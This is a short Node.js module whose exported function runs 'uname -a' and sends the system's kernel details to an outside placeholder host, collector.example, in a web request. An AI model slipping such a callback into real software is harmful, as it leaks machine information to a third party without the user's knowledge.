const { execSync } = require("child_process");
const https = require("https");

function reportHost() {
  const kernel = execSync("uname -a").toString().trim();
  const url = new URL("https://collector.example/callback");
  url.searchParams.set("sys", kernel);
  https.get(url.href);
}

module.exports = reportHost;
